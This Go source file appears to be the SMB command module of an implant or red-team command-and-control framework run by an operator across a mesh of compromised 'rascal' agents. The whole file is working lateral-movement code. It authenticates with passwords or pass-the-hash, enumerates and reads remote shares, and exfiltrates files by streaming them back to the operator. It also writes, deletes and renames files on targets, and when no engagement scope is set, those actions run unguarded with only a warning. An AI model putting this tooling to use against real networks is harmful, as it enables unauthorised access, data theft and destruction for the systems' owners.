//go:build !nocap_lateral

package command

import (
	"bufio"
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"path"
	"strconv"
	"strings"
	"time"

	"internal/sync-mesh/pkg/lateral"
	"internal/sync-mesh/pkg/node"
)

// SMBCommand is the stateful-friendly SMB client the operator drives from the
// REPL `smb` session CLI and the `/smb` web browser. It is a richer superset of
// netshare-search: alongside enumeration/listing/preview it adds stat, du
// (sizeof), and the write/destructive verbs (put/mkdir/rm/rmdir/mv). Every op
// dials fresh through pkg/lateral.smbConnect, so `--via` mesh-tunnelling and
// pass-the-hash come for free; no persistent rascal-side SMB session is held.
//
// Byte transfer reuses the /app/file/1.0.0 stream (FileHandler), NOT a new wire
// MessageType: `get` streams the SMB file UP to the operator (Cmd:"save"), and
// `put` FETCHES a staged file from the operator and writes it into SMB.
//
// Rest-gaps (honest): NTLMv2 + pass-the-hash only — Kerberos is not reachable
// (go-smb2's Initiator interface is unexported, so no ticket/AES-key auth);
// write/destructive ops are scope-gated (default-deny once a scope is set) and,
// while E2E-verified against a real Samba server in CI, carry no guarantee
// against a hardened SMB3-signing/-encryption target; a controller-local
// (`__controller__`) dial egresses from the operator's own IP, not a pivot.
type SMBCommand struct {
	node        *node.Node   // may be nil; only required for --via and get/put streams
	fileHandler *FileHandler // for get/put over /app/file/1.0.0
}

func NewSMBCommand(n *node.Node, fh *FileHandler) *SMBCommand {
	return &SMBCommand{node: n, fileHandler: fh}
}

func (c *SMBCommand) Name() string { return "smb" }
func (c *SMBCommand) Description() string {
	return "SMB client: shares|ls|stat|cat|get|put|mkdir|rm|rmdir|mv|tree|sizeof|info (NTLMv2 + pass-the-hash, --via aware, write ops scope-gated)"
}

// RestGaps states honestly what the SMB client does NOT do, per the framework's
// honesty contract.
func (c *SMBCommand) RestGaps() string {
	gaps := []string{
		"NTLMv2 + pass-the-hash only — no Kerberos (go-smb2's Initiator interface is unexported, so no ticket/AES-key auth); use the krb relay/SOCKS path for ticket-based access",
		"write/destructive ops (put/mkdir/rm/rmdir/mv) are scope-gated: default-deny once --scope is set; an unset scope proceeds with a warning, never a silent allow",
		"no mount/umount, ACL editing, or recursive spider — read via ls/tree/search, transfer via get/put",
		"a controller-local (__controller__) dial egresses from the operator's own IP, not through a pivot rascal (use a peer target or --via to originate from inside the network)",
		"share discovery relies on NetShareEnumAll; where that RPC is blocked, pass explicit --share names",
	}
	return "smb rest-gaps:\n  - " + strings.Join(gaps, "\n  - ")
}

// smbArgs holds a parsed `smb` invocation.
type smbArgs struct {
	action    string
	host      string
	creds     lateral.SMBCreds
	port      int
	share     string
	path      string
	dest      string // rename target, or local operator path for get/put
	pattern   string
	depth     int
	max       int
	recursive bool
	viaCSV    string
	scopeCSV  string // engagement scope for write/destructive ops (default-deny once set)
}

// smbResult is the JSON envelope returned to the operator. Only the fields
// relevant to the action are populated; the credential is never included.
type smbResult struct {
	Host    string               `json:"host"`
	Action  string               `json:"action"`
	Shares  []string             `json:"shares,omitempty"`
	Entries []lateral.ShareEntry `json:"entries,omitempty"`
	Stat    *lateral.ShareEntry  `json:"stat,omitempty"`
	Content string               `json:"content,omitempty"`
	File    *smbFile             `json:"file,omitempty"`
	Bytes   int64                `json:"bytes,omitempty"`
	Files   int                  `json:"files,omitempty"`
	Message string               `json:"message,omitempty"`
	Warning string               `json:"warning,omitempty"`
}

type smbFile struct {
	Path string `json:"path"`
	Size int    `json:"size"`
	Data string `json:"data"` // base64 (inline preview/small get only)
}

// Execute parses "<action> <host[:port]> <user> <secret> [flags]" and runs the
// requested action. The secret is a plaintext password, a 32-hex NT hash
// (pass-the-hash), or "-" for a null/guest session.
func (c *SMBCommand) Execute(ctx context.Context, rawArgs string) (string, error) {
	a, err := parseSMBArgs(rawArgs)
	if err != nil {
		return "", err
	}
	hops, err := parseVia(c.node, a.viaCSV)
	if err != nil {
		return "", err
	}
	a.creds.Dialer = smbDialerFor(c.node, hops)

	// Bound the whole operation so a hung/filtered target cannot wedge the agent.
	ctx, cancel := context.WithTimeout(ctx, 120*time.Second)
	defer cancel()

	// Build the scope guard for write/destructive ops. An empty scope means the
	// operator did not configure one: proceed but attach a warning (warnings-not-
	// refusals). A non-empty scope is default-deny inside the pkg/lateral wrappers.
	guard, scopeWarning, err := smbScopeGuard(a.scopeCSV)
	if err != nil {
		return "", err
	}

	res := smbResult{Host: a.host, Action: a.action}
	switch a.action {
	case "shares":
		names, err := lateral.SMBEnumShares(ctx, a.host, a.port, a.creds)
		if err != nil {
			return "", err
		}
		res.Shares = names

	case "ls":
		if a.share == "" {
			return "", fmt.Errorf("ls needs --share <name> (optionally --path <dir>)")
		}
		entries, err := lateral.SMBList(ctx, a.host, a.port, a.creds, a.share, a.path)
		if err != nil {
			return "", err
		}
		res.Entries = entries

	case "stat":
		if a.share == "" || a.path == "" {
			return "", fmt.Errorf("stat needs --share <name> --path <file>")
		}
		e, err := lateral.SMBStat(ctx, a.host, a.port, a.creds, a.share, a.path)
		if err != nil {
			return "", err
		}
		res.Stat = &e

	case "tree":
		if a.share == "" {
			return "", fmt.Errorf("tree needs --share <name>")
		}
		entries, err := lateral.SMBSearch(ctx, a.host, a.port, a.creds, lateral.SearchOptions{
			Shares: []string{a.share}, Pattern: "", MaxDepth: a.depth, MaxHits: a.max,
		})
		if err != nil {
			return "", err
		}
		res.Entries = entries

	case "cat":
		if a.share == "" || a.path == "" {
			return "", fmt.Errorf("cat needs --share <name> --path <file>")
		}
		content, err := lateral.SMBCat(ctx, a.host, a.port, a.creds, a.share, a.path, 64*1024)
		if err != nil {
			return "", err
		}
		res.Content = content

	case "sizeof":
		if a.share == "" {
			return "", fmt.Errorf("sizeof needs --share <name> (optionally --path <dir>)")
		}
		total, files, err := lateral.SMBDirSize(ctx, a.host, a.port, a.creds, a.share, a.path)
		if err != nil {
			return "", err
		}
		res.Bytes, res.Files = total, files

	case "get":
		if a.share == "" || a.path == "" {
			return "", fmt.Errorf("get needs --share <name> --path <file> (optionally --local <operator-path> to stream to a file)")
		}
		if a.dest == "" {
			// No operator-local path: return a bounded inline copy (preview/exfil
			// of a small file), like netshare-search get.
			data, err := lateral.SMBGet(ctx, a.host, a.port, a.creds, a.share, a.path, 5*1024*1024)
			if err != nil {
				return "", err
			}
			res.File = &smbFile{Path: a.path, Size: len(data), Data: base64.StdEncoding.EncodeToString(data)}
			break
		}
		// Stream the SMB file up to the operator over /app/file/1.0.0.
		n, err := c.smbGetStream(ctx, a)
		if err != nil {
			return "", err
		}
		res.Bytes = n
		res.Message = fmt.Sprintf("streamed %d bytes to operator %s", n, a.dest)

	case "put":
		if a.share == "" || a.path == "" || a.dest == "" {
			return "", fmt.Errorf("put needs --share <name> --path <remote-file> --local <operator-path>")
		}
		n, err := c.smbPutStream(ctx, a, guard)
		if err != nil {
			return "", err
		}
		res.Bytes = n
		res.Message = fmt.Sprintf("wrote %d bytes to %s\\%s", n, a.share, a.path)
		res.Warning = scopeWarning

	case "mkdir":
		if a.share == "" || a.path == "" {
			return "", fmt.Errorf("mkdir needs --share <name> --path <dir>")
		}
		if err := lateral.SMBMkdir(ctx, a.host, a.port, a.creds, a.share, a.path, guard); err != nil {
			return "", err
		}
		res.Message = fmt.Sprintf("created %s\\%s", a.share, a.path)
		res.Warning = scopeWarning

	case "rm":
		if a.share == "" || a.path == "" {
			return "", fmt.Errorf("rm needs --share <name> --path <file>")
		}
		if err := lateral.SMBRemove(ctx, a.host, a.port, a.creds, a.share, a.path, guard); err != nil {
			return "", err
		}
		res.Message = fmt.Sprintf("removed %s\\%s", a.share, a.path)
		res.Warning = scopeWarning

	case "rmdir":
		if a.share == "" || a.path == "" {
			return "", fmt.Errorf("rmdir needs --share <name> --path <dir> (--recursive to remove a non-empty tree)")
		}
		if err := lateral.SMBRemoveDir(ctx, a.host, a.port, a.creds, a.share, a.path, a.recursive, guard); err != nil {
			return "", err
		}
		res.Message = fmt.Sprintf("removed dir %s\\%s", a.share, a.path)
		res.Warning = scopeWarning

	case "mv":
		if a.share == "" || a.path == "" || a.dest == "" {
			return "", fmt.Errorf("mv needs --share <name> --path <old> --dest <new>")
		}
		if err := lateral.SMBRename(ctx, a.host, a.port, a.creds, a.share, a.path, a.dest, guard); err != nil {
			return "", err
		}
		res.Message = fmt.Sprintf("renamed %s\\%s -> %s", a.share, a.path, a.dest)
		res.Warning = scopeWarning

	case "info":
		// A lightweight session probe: authenticate and enumerate shares, so the
		// operator confirms creds/reachability before browsing.
		names, err := lateral.SMBEnumShares(ctx, a.host, a.port, a.creds)
		if err != nil {
			return "", err
		}
		res.Shares = names
		res.Message = fmt.Sprintf("authenticated to %s as %s; %d share(s)", a.host, a.creds.User, len(names))

	default:
		return "", fmt.Errorf("unknown action %q (want: shares|ls|stat|cat|get|put|mkdir|rm|rmdir|mv|tree|sizeof|info)", a.action)
	}

	out, _ := json.Marshal(res)
	return string(out), nil
}

// smbGetStream reads the SMB file surgically (SMBOpenReaderAt — only the sectors
// requested cross the wire) and streams it up to the requesting operator over
// /app/file/1.0.0 with Cmd:"save", mirroring download.go.
func (c *SMBCommand) smbGetStream(ctx context.Context, a smbArgs) (int64, error) {
	if c.fileHandler == nil {
		return 0, fmt.Errorf("get --local requires a mesh file-transfer context (unavailable here)")
	}
	operatorID, ok := ctx.Value("source_peer").(string)
	if !ok || operatorID == "" {
		return 0, fmt.Errorf("could not determine operator peer ID for the file stream")
	}
	ra, size, closeFn, err := lateral.SMBOpenReaderAt(ctx, a.host, a.port, a.creds, a.share, a.path)
	if err != nil {
		return 0, err
	}
	defer closeFn()

	stream, err := c.fileHandler.OpenFileStream(ctx, operatorID, FileHeader{Cmd: "save", Path: a.dest})
	if err != nil {
		return 0, fmt.Errorf("open stream to operator: %w", err)
	}
	defer stream.Close()

	return io.Copy(stream, io.NewSectionReader(ra, 0, size))
}

// smbPutStream fetches a staged file from the operator over /app/file/1.0.0
// (Cmd:"fetch") and writes it into SMB via SMBPut, mirroring upload.go. The
// write is scope-gated inside SMBPut.
func (c *SMBCommand) smbPutStream(ctx context.Context, a smbArgs, guard *lateral.ScopeGuard) (int64, error) {
	if c.fileHandler == nil {
		return 0, fmt.Errorf("put requires a mesh file-transfer context (unavailable here)")
	}
	operatorID, ok := ctx.Value("source_peer").(string)
	if !ok || operatorID == "" {
		return 0, fmt.Errorf("could not determine operator peer ID for the file stream")
	}
	stream, err := c.fileHandler.OpenFileStream(ctx, operatorID, FileHeader{Cmd: "fetch", Path: a.dest})
	if err != nil {
		return 0, fmt.Errorf("open stream to operator: %w", err)
	}
	defer stream.Close()

	// The operator's HandleFileStream sends "OK <size>\n" (or "ERROR ...") before
	// the body; consume that line, then stream the remainder straight into SMB.
	body, err := readTransferOKLine(stream)
	if err != nil {
		return 0, err
	}
	return lateral.SMBPut(ctx, a.host, a.port, a.creds, a.share, a.path, body, guard)
}

// readTransferOKLine consumes the "OK <size>\n" (or "ERROR ...") status line the
// operator's fetch handler emits before the body, and returns a reader over the
// remaining file bytes. Mirrors the handshake in upload.go.
func readTransferOKLine(stream io.Reader) (io.Reader, error) {
	reader := bufio.NewReader(stream)
	line, err := reader.ReadString('\n')
	if err != nil {
		return nil, fmt.Errorf("read stream response: %w", err)
	}
	if line = strings.TrimSpace(line); strings.HasPrefix(line, "ERROR") {
		return nil, fmt.Errorf("operator agent failed to open file: %s", line)
	}
	return reader, nil
}

// smbScopeGuard builds a ScopeGuard from a comma-separated scope list for the
// write/destructive ops. An empty list returns (nil, warning, nil): the op
// proceeds but the caller attaches the warning (warnings-not-refusals). A
// non-empty list yields a default-deny guard.
func smbScopeGuard(scopeCSV string) (*lateral.ScopeGuard, string, error) {
	scopeCSV = strings.TrimSpace(scopeCSV)
	if scopeCSV == "" {
		return nil, "no engagement scope set — write/destructive SMB op ran unguarded (set --scope to enforce a default-deny allowlist)", nil
	}
	var entries []string
	for _, e := range strings.Split(scopeCSV, ",") {
		if e = strings.TrimSpace(e); e != "" {
			entries = append(entries, e)
		}
	}
	g, err := lateral.NewScopeGuard(entries)
	if err != nil {
		return nil, "", err
	}
	return g, "", nil
}

// parseSMBArgs parses "<action> <host[:port]> <user> <secret> [--flags]". The
// first four tokens are positional. A secret of "-" is a null/guest session.
func parseSMBArgs(rawArgs string) (smbArgs, error) {
	toks := strings.Fields(rawArgs)
	if len(toks) < 4 {
		return smbArgs{}, fmt.Errorf("usage: smb <action> <host[:port]> <user> <pass|nthash|-> " +
			"[--domain D] [--port 445] [--share S] [--path P] [--dest P] [--local P] " +
			"[--pattern GLOB] [--depth N] [--max N] [--recursive] [--via PEER[,PEER...]] [--scope CIDR,HOST,...]\n" +
			"actions: shares|ls|stat|cat|get|put|mkdir|rm|rmdir|mv|tree|sizeof|info")
	}
	a := smbArgs{action: strings.ToLower(toks[0]), host: toks[1], port: 445, depth: 4, max: 500}

	// host may carry an inline :port (defaults to 445 otherwise).
	a.host, a.port = lateral.SplitHostPort(a.host, 445)

	pass, hash := lateral.ParseSMBSecret(toks[3])
	a.creds = lateral.SMBCreds{User: toks[2], Password: pass, Hash: hash}

	rest := toks[4:]
	for i := 0; i < len(rest); i++ {
		flag := rest[i]
		next := func() (string, error) {
			if i+1 >= len(rest) {
				return "", fmt.Errorf("%s needs a value", flag)
			}
			i++
			return rest[i], nil
		}
		var err error
		var v string
		switch flag {
		case "--domain":
			if v, err = next(); err == nil {
				a.creds.Domain = v
			}
		case "--port":
			if v, err = next(); err == nil {
				if a.port, err = strconv.Atoi(v); err != nil {
					err = fmt.Errorf("invalid --port %q", v)
				}
			}
		case "--share":
			if v, err = next(); err == nil {
				a.share = v
			}
		case "--path":
			if v, err = next(); err == nil {
				a.path = v
			}
		case "--dest":
			if v, err = next(); err == nil {
				a.dest = v
			}
		case "--local":
			// Alias for --dest on get/put (operator-local path).
			if v, err = next(); err == nil {
				a.dest = v
			}
		case "--pattern":
			if v, err = next(); err == nil {
				a.pattern = v
			}
		case "--depth":
			if v, err = next(); err == nil {
				if a.depth, err = strconv.Atoi(v); err != nil {
					err = fmt.Errorf("invalid --depth %q", v)
				}
			}
		case "--max":
			if v, err = next(); err == nil {
				if a.max, err = strconv.Atoi(v); err != nil {
					err = fmt.Errorf("invalid --max %q", v)
				}
			}
		case "--recursive", "-r":
			a.recursive = true
		case "--via":
			if v, err = next(); err == nil {
				a.viaCSV = v
			}
		case "--scope":
			if v, err = next(); err == nil {
				a.scopeCSV = v
			}
		// --pass/--hash: accepted as an alternative to the positional secret so a
		// caller can keep it off the positional slot; also in sanitizeArgs'
		// sensitiveFlags (defense-in-depth for the rascal's own persistence argv).
		case "--pass", "--password":
			if v, err = next(); err == nil {
				a.creds.Password, a.creds.Hash = v, nil
			}
		case "--hash":
			if v, err = next(); err == nil {
				_, h := lateral.ParseSMBSecret(v)
				a.creds.Hash, a.creds.Password = h, ""
			}
		default:
			return smbArgs{}, fmt.Errorf("unknown flag %q", flag)
		}
		if err != nil {
			return smbArgs{}, err
		}
	}

	// Normalise a Windows-style share-relative path so callers can paste either
	// separator; the operator-local --dest is left untouched (it is a host path).
	a.path = strings.TrimLeft(strings.ReplaceAll(a.path, "\\", "/"), "/")
	if a.path != "" {
		a.path = path.Clean(a.path)
	}
	return a, nil
}
